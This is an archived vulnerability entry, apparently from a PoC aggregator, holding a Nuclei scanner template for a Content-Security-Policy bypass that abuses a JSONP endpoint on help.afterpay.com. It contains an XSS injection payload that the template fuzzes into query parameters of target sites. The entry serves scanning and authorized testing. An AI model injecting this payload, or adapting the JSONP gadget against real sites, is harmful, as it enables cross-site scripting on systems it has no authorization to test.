---
title: 'afterpay-help-csp-bypass: Content-Security-Policy Bypass - Afterpay Help'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Afterpay Help
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/afterpay-help-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/_z1MZRv_GI8ce-mujezs4w4503RCAPfnjB_X25ddrQHnCI9cmn5l2Q2IWJfDobKspqp-kjHdKbQZeagsSA8aG3bCKWQR4CT1yErbxukIIjHWNvO0uFdW
references:
- https://s4e.io/tools/afterpay-help-content-security-policy-bypass-scanner
- https://support.google.com/chrome/thread/196418113/content-security-policy-cors-policy-blocking-afterpay-login-portals-scripts-chrome-only-issue?hl=en
- https://help.afterpay.com/hc/en-us
- https://issues.chromium.org/issues/40889442
---

# afterpay-help-csp-bypass: Content-Security-Policy Bypass - Afterpay Help

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_z1MZRv_GI8ce-mujezs4w4503RCAPfnjB_X25ddrQHnCI9cmn5l2Q2IWJfDobKspqp-kjHdKbQZeagsSA8aG3bCKWQR4CT1yErbxukIIjHWNvO0uFdW) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Afterpay Help
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: afterpay-help-csp-bypass

info:
  name: Content-Security-Policy Bypass - Afterpay Help
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,afterpay-help,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "afterpay.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: afterpay_help_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://help.afterpay.com/sc/faye/?message=[{%22channel%22:%22%22}]&jsonp=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "afterpay_help_csp_xss == true"
# digest: 490a00463044022050685870a391c58086f76638946e908a1c34817ca3d58ab871ce433e8a4d9a8d02201a3a44fa8c759b5df61b2fc465c16ec3f251400f7dca5a90104879679a9eb92d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_afterpay-help-csp-bypass-content-security-policy-bypass-afterpay-help.yaml`](../../pocs/2025/2025_afterpay-help-csp-bypass-content-security-policy-bypass-afterpay-help.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/afterpay-help-csp-bypass.yaml
- https://s4e.io/tools/afterpay-help-content-security-policy-bypass-scanner
- https://support.google.com/chrome/thread/196418113/content-security-policy-cors-policy-blocking-afterpay-login-portals-scripts-chrome-only-issue?hl=en
- https://help.afterpay.com/hc/en-us
- https://issues.chromium.org/issues/40889442
